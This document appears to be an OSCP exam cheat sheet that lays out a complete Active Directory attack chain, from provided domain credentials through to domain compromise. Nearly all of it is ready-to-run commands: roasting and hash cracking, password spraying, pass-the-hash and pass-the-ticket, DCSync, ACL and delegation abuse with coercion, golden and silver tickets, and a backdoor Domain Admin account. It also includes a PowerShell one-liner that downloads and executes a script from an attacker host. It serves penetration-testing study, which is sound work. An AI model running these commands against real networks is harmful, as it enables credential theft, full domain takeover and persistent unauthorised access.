
## 🏰 Active Directory Attack Chains

> [!ATTENTION]
> **ASSUMED BREACH**
> Treat the provided domain credentials as the starting foothold. Enumerate AD immediately and build the path MS01 → MS02 → DC.
>


### [ ] ⚠️ CRITICAL: OSCP AD SET IS ASSUMED BREACH

The exam provides you with **valid domain credentials** at the start.

Example provided info:

> [!EXAMPLE]
> **⚠️ CRITICAL: OSCP AD SET IS ASSUMED BREACH**
>
```
Domain:    CORP.LOCAL
DC IP:     192.168.x.100
MS01 IP:   192.168.x.101  (your entry machine — you get shell here)
MS02 IP:   10.10.10.50    (internal — must pivot from MS01)
Username:  stephanie
Password:  Password123


```


> [!ATTENTION]
> **DO NOT WASTE TIME**
> Valid credentials are already available. Start authenticated AD enumeration immediately.
>
>
> **Start enumerating AD immediately with these credentials.**


### [ ] AD Attack Chain — Full Flow

> [!EXAMPLE]
> **AD Attack Chain — Full Flow**
>
```
PROVIDED CREDS (stephanie:Password123)
        │
        ▼
Phase 1: RAPID AD ENUMERATION
    BloodHound + nxc + PowerView
        │
        ▼
Phase 2: QUICK WINS (do ALL simultaneously)
    ├── AS-REP Roasting
    ├── Kerberoasting  
    ├── Password in descriptions
    ├── SMB share hunting
    └── GPP/SYSVOL passwords
        │
        ▼
Phase 3: FOOTHOLD ON MS01 (local.txt = 10 pts)
    Use found creds / exploit to get shell + privesc to SYSTEM/admin
        │
        ▼
Phase 4: PIVOT TO MS02 (local.txt = 10 pts)
    Setup tunnel → lateral move with found creds/hashes
        │
        ▼
Phase 5: ESCALATE TO DOMAIN ADMIN
    ACL abuse / DCSync / Delegation / GPO abuse
        │
        ▼
Phase 6: OWN DC (proof.txt = 20 pts)
    PSExec/WMIexec as DA → dump NTDS → Golden Ticket


```


### [ ] Phase 1: AD Enumeration with Provided Creds

> [!EXAMPLE]
> **Phase 1: AD Enumeration with Provided Creds**
>
```
# ── BloodHound Collection (FIRST THING TO RUN) ──────────────
# From attacker Linux:
bloodhound-python -u stephanie -p 'Password123' \
    -d corp.local -ns 192.168.x.100 -c All --zip
# Import ZIP into BloodHound GUI → run these queries:
# → "Find Shortest Paths to Domain Admins"
# → "Find All Kerberoastable Users"
# → "Find AS-REP Roastable Users"
# → "Computers with Unconstrained Delegation"
# → "Find Principals with DCSync Rights"

# After getting shell on MS01, run SharpHound from inside:
.\SharpHound.exe -c All --domain corp.local --zipfilename bh.zip
# Transfer ZIP to attacker → import

# ── nxc Domain Recon ────────────────────────────────────────
nxc smb 192.168.x.100 -u stephanie -p 'Password123' \
    --shares --users --groups --pass-pol
nxc smb 192.168.x.100 -u stephanie -p 'Password123' \
    --users --rid-brute

# ── LDAP Enumeration ────────────────────────────────────────
ldapsearch -x -H ldap://192.168.x.100 \
    -D "stephanie@corp.local" -w 'Password123' \
    -b "DC=corp,DC=local" "(objectClass=user)" \
    sAMAccountName description memberOf

# Find users with passwords in description field (VERY COMMON in OSCP):
ldapsearch -x -H ldap://192.168.x.100 \
    -D "stephanie@corp.local" -w 'Password123' \
    -b "DC=corp,DC=local" \
    "(&(objectClass=user)(description=*))" sAMAccountName description

# ── PowerView (from Windows victim) ─────────────────────────
. .\PowerView.ps1
# or:
powershell -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/PowerView.ps1')"

Get-DomainUser -Properties samaccountname,description | Where-Object {$_.description}
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
Get-DomainComputer | select name,operatingsystem,dnshostname
Get-DomainGPO | select displayname,gpcfilesyspath
Get-DomainTrust
Find-DomainShare -CheckShareAccess | select name,path
Get-DomainObjectAcl -Identity "Domain Admins" -ResolveGUIDs | \
    ? {$_.ActiveDirectoryRights -match "Write|All|Force"}

```


### [ ] Phase 2: Credential Attacks (Quick Wins)
> [!WARNING]
> **LOCKOUT / OPSEC CHECK**
> Know the authentication policy before spraying or brute-forcing. Record valid credentials immediately.
>

#### [ ] AS-REP Roasting

> [!EXAMPLE]
> **Phase 2: Credential Attacks (Quick Wins)**
>
```
# From attacker (with provided creds — authenticated):
GetNPUsers.py corp.local/stephanie:'Password123' \
    -dc-ip 192.168.x.100 -request -format hashcat -outputfile asrep.txt

# Check all domain users for pre-auth disabled:
GetNPUsers.py corp.local/ -usersfile domain_users.txt \
    -dc-ip 192.168.x.100 -no-pass -format hashcat

# From Windows (Rubeus):
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# Crack:
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

```


#### [ ] Kerberoasting

> [!EXAMPLE]
> **Phase 2: Credential Attacks (Quick Wins)**
>
```
# From attacker:
GetUserSPNs.py corp.local/stephanie:'Password123' \
    -dc-ip 192.168.x.100 -request -outputfile kerb.txt

# With NTLM hash:
GetUserSPNs.py corp.local/stephanie \
    -hashes :<NTLM_HASH> -dc-ip 192.168.x.100 -request -outputfile kerb.txt

# From Windows (Rubeus):
.\Rubeus.exe kerberoast /format:hashcat /outfile:kerb.txt

# Crack:
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule

```


#### [ ] Password Spray (with lockout awareness)

> [!EXAMPLE]
> **Phase 2: Credential Attacks (Quick Wins)**
>
```
# Check lockout policy FIRST:
nxc smb 192.168.x.100 -u stephanie -p 'Password123' --pass-pol

# Spray slowly (1 attempt per user, avoid lockout):
nxc smb 192.168.x.100 -u domain_users.txt -p 'Password123' \
    --continue-on-success 2>/dev/null | grep "+"
kerbrute passwordspray -d corp.local --dc 192.168.x.100 \
    domain_users.txt 'Password123'
kerbrute passwordspray -d corp.local --dc 192.168.x.100 \
    domain_users.txt 'Corp2024!'

# Common patterns to try (1 pass per spray, wait between rounds):
# Password123, Welcome1, Summer2024!, Corp2024!, Company@123
# <Season><Year>!, <CompanyName>1, <CompanyName>@123

```


#### [ ] GPP / SYSVOL

> [!EXAMPLE]
> **Phase 2: Credential Attacks (Quick Wins)**
>
```
# nxc module (fastest):
nxc smb 192.168.x.100 -u stephanie -p 'Password123' -M gpp_password
nxc smb 192.168.x.100 -u stephanie -p 'Password123' -M gpp_autologin

# Manual check:
smbclient //192.168.x.100/SYSVOL -U 'corp.local/stephanie%Password123'
# Search for cpassword in Groups.xml
find /mnt/sysvol -name "*.xml" 2>/dev/null | xargs grep -l "cpassword"
gpp-decrypt <CPASSWORD_VALUE>

```


### [ ] Phase 3 & 4: Lateral Movement

#### [ ] Pass-the-Hash

> [!EXAMPLE]
> **Phase 3 & 4: Lateral Movement**
>
```
# Verify hash works:
nxc smb <TARGET_IP> -u Administrator -H <NTLM_HASH> --local-auth
nxc smb <TARGET_IP> -u user -H <NTLM_HASH>

# Spray hash across subnet:
nxc smb 10.10.10.0/24 -u Administrator -H <NTLM_HASH> \
    --local-auth --continue-on-success | grep "+"

# Get interactive shell:
psexec.py corp.local/Administrator@<TARGET_IP> -hashes :<NTLM_HASH>
wmiexec.py corp.local/Administrator@<TARGET_IP> -hashes :<NTLM_HASH>
smbexec.py corp.local/Administrator@<TARGET_IP> -hashes :<NTLM_HASH>   # no binary on disk
evil-winrm -i <TARGET_IP> -u Administrator -H <NTLM_HASH>

# WMIexec is stealthiest (no service creation):
wmiexec.py -hashes :<NTLM_HASH> corp.local/user@<TARGET_IP>

```


#### [ ] Pass-the-Ticket

> [!EXAMPLE]
> **Phase 3 & 4: Lateral Movement**
>
```
# List tickets on Windows victim:
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:<LUID> /service:krbtgt /nowrap
.\Rubeus.exe ptt /ticket:<BASE64_TICKET>

# Import ticket and use:
.\Rubeus.exe asktgt /user:administrator /rc4:<NTLM_HASH> \
    /domain:corp.local /dc:192.168.x.100 /ptt
# Now access resources:
dir \\<TARGET_FQDN>\C$

# From Linux:
export KRB5CCNAME=/tmp/ticket.ccache
psexec.py -k -no-pass corp.local/administrator@<TARGET_FQDN>

```


#### [ ] Overpass-the-Hash

> [!EXAMPLE]
> **Phase 3 & 4: Lateral Movement**
>
```
# Use NTLM hash to get Kerberos TGT:
.\Rubeus.exe asktgt /user:user /rc4:<NTLM_HASH> /domain:corp.local /ptt
# Then access resources natively

# Linux:
getTGT.py corp.local/user -hashes :<NTLM_HASH> -dc-ip 192.168.x.100
export KRB5CCNAME=user.ccache
psexec.py -k -no-pass corp.local/user@<TARGET_FQDN>

```


### [ ] Phase 5: Privilege Escalation to Domain Admin
> [!ATTENTION]
> **POST-EXPLOIT CHECKPOINT**
> Run automated enumeration, then manually verify the high-value findings. Do not stop at the first non-result.
>

#### [ ] DCSync Attack

> [!EXAMPLE]
> **Phase 5: Privilege Escalation to Domain Admin**
>
```
# Check if current user has replication rights (BloodHound shows this):
# Or manual check:
Get-DomainObjectAcl -Identity "DC=corp,DC=local" -ResolveGUIDs | \
    ? {($_.ObjectAceType -match "Replication-Get") -and \
       ($_.ActiveDirectoryRights -match "ExtendedRight")}

# Execute DCSync from Linux:
secretsdump.py corp.local/user:'pass'@192.168.x.100 -just-dc
secretsdump.py corp.local/user:'pass'@192.168.x.100 -just-dc-user krbtgt
secretsdump.py corp.local/user:'pass'@192.168.x.100 -just-dc-user Administrator

# From Windows (mimikatz):
lsadump::dcsync /user:krbtgt /domain:corp.local
lsadump::dcsync /user:Administrator /domain:corp.local
lsadump::dcsync /all /domain:corp.local     # ALL hashes

```


#### [ ] ACL Abuse — Common Paths from BloodHound

> [!EXAMPLE]
> **Phase 5: Privilege Escalation to Domain Admin**
>
```
# ── GenericAll / GenericWrite on USER → Force password reset ─
# PowerView:
Set-DomainUserPassword -Identity targetuser \
    -AccountPassword (ConvertTo-SecureString 'Hacked123!' -AsPlainText -Force) \
    -Credential $cred

# ── GenericAll / GenericWrite on GROUP → Add to group ────────
Add-DomainGroupMember -Identity "Domain Admins" -Members stephanie
# Verify:
Get-DomainGroupMember -Identity "Domain Admins"

# ── WriteDACL on Domain Object → Grant yourself DCSync ───────
Add-DomainObjectAcl -TargetIdentity "DC=corp,DC=local" \
    -PrincipalIdentity stephanie \
    -Rights DCSync
# Now run secretsdump

# ── ForceChangePassword → Reset user's password ──────────────
Set-DomainUserPassword -Identity targetuser \
    -AccountPassword (ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force)

# ── WriteOwner → take ownership then GenericAll ───────────────
Set-DomainObjectOwner -Identity targetobject -OwnerIdentity stephanie
Add-DomainObjectAcl -TargetIdentity targetobject \
    -PrincipalIdentity stephanie -Rights All

# ── GenericAll on Computer → RBCD Attack ─────────────────────
# Step 1: Create attacker-controlled computer account:
addcomputer.py -computer-name 'ATTACKPC$' -computer-pass 'Attack123!' \
    'corp.local/stephanie:Password123' -dc-ip 192.168.x.100

# Step 2: Set msDS-AllowedToActOnBehalfOfOtherIdentity on target computer:
rbcd.py -delegate-to <TARGET_COMPUTER>$ -delegate-from ATTACKPC$ \
    -dc-ip 192.168.x.100 -action write 'corp.local/stephanie:Password123'

# Step 3: Get impersonated service ticket:
getST.py -spn cifs/<TARGET_FQDN> -impersonate Administrator \
    'corp.local/ATTACKPC$:Attack123!' -dc-ip 192.168.x.100

# Step 4: Use ticket:
export KRB5CCNAME=Administrator@cifs_<TARGET_FQDN>@CORP.LOCAL.ccache
secretsdump.py -k -no-pass corp.local/Administrator@<TARGET_FQDN>
psexec.py -k -no-pass corp.local/Administrator@<TARGET_FQDN>

```


#### [ ] Constrained Delegation Abuse

> [!EXAMPLE]
> **Phase 5: Privilege Escalation to Domain Admin**
>
```
# Find constrained delegation accounts:
Get-DomainUser -TrustedToAuth | select samaccountname,msDS-AllowedToDelegateTo
Get-DomainComputer -TrustedToAuth | select name,msDS-AllowedToDelegateTo

# Abuse S4U2Self + S4U2Proxy:
getST.py -spn cifs/<TARGET_FQDN> -impersonate Administrator \
    -dc-ip 192.168.x.100 'corp.local/<DELEG_USER>:<DELEG_PASS>'

export KRB5CCNAME=Administrator@cifs_<TARGET_FQDN>@CORP.LOCAL.ccache
psexec.py -k -no-pass corp.local/Administrator@<TARGET_FQDN>

```


#### [ ] Unconstrained Delegation Abuse

> [!EXAMPLE]
> **Phase 5: Privilege Escalation to Domain Admin**
>
```
# Find computers with unconstrained delegation:
Get-DomainComputer -Unconstrained | select name,dnshostname
# DCs always have this — look for non-DC machines

# If you own the unconstrained delegation machine:
# Step 1: Monitor for incoming tickets:
.\Rubeus.exe monitor /interval:5 /filteruser:DC$

# Step 2: Coerce DC to authenticate to your machine (PrinterBug / PetitPotam):
python3 printerbug.py corp.local/stephanie:'Password123'@<DC_IP> <UNCONS_DELEG_IP>
python3 PetitPotam.py -u stephanie -p 'Password123' <UNCONS_DELEG_IP> <DC_IP>

# Step 3: Capture TGT in Rubeus output → import:
.\Rubeus.exe ptt /ticket:<BASE64_TICKET>

# Step 4: DCSync:
lsadump::dcsync /user:krbtgt

```


### [ ] Phase 6: Domain Dominance

> [!EXAMPLE]
> **Phase 6: Domain Dominance**
>
```
# ── Golden Ticket ────────────────────────────────────────────
# Requirements: krbtgt NTLM hash + Domain SID (from secretsdump)
# Get domain SID:
lookupsid.py corp.local/user:'pass'@192.168.x.100 | grep "Domain SID"
# Or from secretsdump output

# Linux — create + use:
ticketer.py -nthash <KRBTGT_NTLM_HASH> \
    -domain-sid S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX \
    -domain corp.local Administrator
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass corp.local/Administrator@<DC_FQDN>

# Windows (mimikatz):
kerberos::golden /user:Administrator /domain:corp.local \
    /sid:S-1-5-21-XXX /krbtgt:<KRBTGT_NTLM_HASH> /ptt
misc::cmd

# ── Silver Ticket ────────────────────────────────────────────
ticketer.py -nthash <SERVICE_ACCOUNT_NTLM> \
    -domain-sid S-1-5-21-XXX -domain corp.local \
    -spn cifs/<TARGET_FQDN> Administrator
export KRB5CCNAME=Administrator.ccache
smbclient.py -k -no-pass //<TARGET_FQDN>/C$

# ── Dump Everything ──────────────────────────────────────────
secretsdump.py corp.local/Administrator:'pass'@192.168.x.100 -just-dc
# Or PTH:
secretsdump.py -hashes <LM>:<NTLM> corp.local/Administrator@192.168.x.100

# ── Persist (exam note-taking, not needed for points) ────────
net user backdoor P@ssw0rd! /add /domain
net group "Domain Admins" backdoor /add /domain

```


---

